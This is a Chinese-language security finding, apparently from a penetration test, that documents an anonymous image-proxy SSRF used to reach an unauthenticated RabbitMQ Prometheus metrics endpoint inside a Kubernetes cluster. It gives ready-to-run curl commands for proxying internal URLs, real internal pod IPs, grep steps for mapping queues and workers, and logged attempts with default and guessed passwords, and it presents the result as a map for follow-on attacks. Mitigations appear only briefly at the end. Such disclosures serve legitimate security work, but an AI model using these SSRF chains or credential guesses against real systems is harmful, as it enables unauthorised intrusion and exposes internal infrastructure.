# RabbitMQ rabbitmq_prometheus :9419 无鉴权（经匿名图片代理 GET-SSRF）

## 0. 结论
RabbitMQ 3.12.10 三节点集群（namespace rabbitmq）的 rabbitmq_prometheus 插件监听 9419，
**完全无鉴权**：匿名 GET /metrics 返回 200 / 约 1.1MB OpenMetrics，明文包含
集群名、节点名、vhost 划分、每个队列的积压与消费者数、消费端 Pod/worker 名。
同一 Pod 的 management 15672 强制 Basic 认证（401），说明 9419 的暴露是独立缺陷，
而不是“整个 RabbitMQ 免鉴权”。

## 1. 前置条件
- 站点存在匿名、回显上游 2xx body 的 GET-SSRF（本型：
  `GET https://<SITE>/cdn/images/<任意随机hash>/?url=<URL编码内网URL>`，
  后端缓存 key=md5(url)，hash 每次换随机值以避缓存）。
- SSRF 出口可路由到目标 K8s Pod 网段（本例 10.3.0.0/16）。
- 本机有系统代理时必须 `curl --noproxy '*'`；url 参数整体编码（`-G --data-urlencode`）。

## 2. 定位节点（Pod IP 会漂移，现查）
```bash
curl -sS --noproxy '*' -G \
  'https://<SITE>/cdn/images/<rand>/?url=' \
  --data-urlencode 'url=http://prometheus.<cluster>.<env>.<brand>.pro/api/v1/query?query=kube_pod_info{namespace="rabbitmq"}'
```
读出 `pod="rabbitmq-0|1|2"` 的 `pod_ip`。本例：
rabbitmq-0=10.3.60.212、rabbitmq-1=10.3.114.103、rabbitmq-2=10.3.60.216。

## 3. 主验证
```bash
curl -sS --noproxy '*' -m 60 -o rmq_9419.body \
  -w '%{http_code} %{size_download} %{content_type}\n' \
  -G 'https://<SITE>/cdn/images/<rand>/?url=' \
  --data-urlencode 'url=http://<POD_IP>:9419/metrics'
```
实测回显：`200 1100603 application/openmetrics-text`（curl size_download=1,100,603）。

正文关键行：
```
rabbitmq_build_info{rabbitmq_version="3.12.10",prometheus_plugin_version="3.12.10",erlang_version="26.1.2"} 1
rabbitmq_identity_info{rabbitmq_cluster="rabbitmq",rabbitmq_node="rabbit@rabbitmq-0.rabbitmq-headless.rabbitmq.svc.cluster.local",...} 1
rabbitmq_queue_messages{queue="transactions",vhost="/"} 1
rabbitmq_queue_messages{queue="analytics",vhost="/"} 2676
rabbitmq_queue_messages{queue="default",vhost="/"} 157
rabbitmq_queue_messages{queue="clickhouse",vhost="datacore"} 0
rabbitmq_queue_consumers{queue="transactions",vhost="/"} 30
```

## 4. 抽取拓扑
```bash
grep -E 'rabbitmq_build_info|rabbitmq_identity_info' rmq_9419.body
grep -E '^rabbitmq_queue_(messages|consumers)\{' rmq_9419.body | sort -u
grep -oE 'vhost="[^"]+"' rmq_9419.body | sort | uniq -c
grep -oE 'queue="[^"]+"' rmq_9419.body | sort | uniq -c
```
本例观测到的分层：vhost `/` 约 190 个队列（主业务）、`datacore` 10 个队列
（clickhouse / aggregates / reports，向 ClickHouse 汇聚）。
消费者指标给出消费端部署名与副本数（admin 侧 celery 交易 worker 全 30 个副本、
analytics/default/celery/pixels 等 worker 池），等于内部任务处理面地图。

## 5. 阴性/正控（务必做，避免误判）
```bash
# 管理 API 需要认证 → 代理侧 404（上游 401）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -G \
  'https://<SITE>/cdn/images/<rand>/?url=' \
  --data-urlencode 'url=http://rabbitmq.<cluster>.<env>.<brand>.pro/api/overview'

# OAuth 是否启用（排除 OAuth client secret 类 CVE）
curl -sS --noproxy '*' -G 'https://<SITE>/cdn/images/<rand>/?url=' \
  --data-urlencode 'url=http://rabbitmq.<cluster>.<env>.<brand>.pro/api/auth'
# → {"oauth_enabled":false}

# 代理是否透传 URL 内嵌 Basic（能力边界）
# 正控 http://user:pass@httpbin.org/basic-auth/user/pass → 200
# 负控 http://httpbin.org/basic-auth/user/pass           → 401
```
弱口令尝试记录（本例均 401，不做默认假设）：`monkeytilt:monkeytilt123`、
`guest:guest`、`user:monkeytilt123` 对 `/api/overview` 全部失败；
9419 无需任何凭据，因此口令面不是本条的利用路径。

## 6. 判据 / 失败排查
- 命中：HTTP 200 且正文含 `rabbitmq_build_info` / `rabbitmq_queue_messages{queue=...}` /
  `rabbitmq_identity_info`。仅 9419 端口连通不算。
- 只试 15672 得 401 就下结论“RabbitMQ 安全”是常见漏判 —— 9419 与 15672 鉴权独立配置。
- 返回旧数据：hash 换了但后端按 md5(url) 命中缓存 → 再换 hash 或附加无意义 query。
- 返回 404/502：Pod IP 已漂移（回 Prometheus 重查），或本机系统代理介入（--noproxy '*'）。
- PromQL 丢失：url 未整体编码，`&` 截断 → 用 `-G --data-urlencode`。

## 7. 影响与后续
只读暴露，但直接给出生产 MQ 的完整拓扑：vhost/队列命名暴露业务分层与资金相关链路
（transactions、aggregates、reports、clickhouse），消费者数暴露 worker 部署与规模。
可作为后续定位管理 API、队列内容读取或对消费端任务接口定向测试的地图。
缓解：9419 不应出 Pod/公网，或启用 `prometheus.ssl`/basic auth + NetworkPolicy；
同时收紧图片代理的 url 白名单。
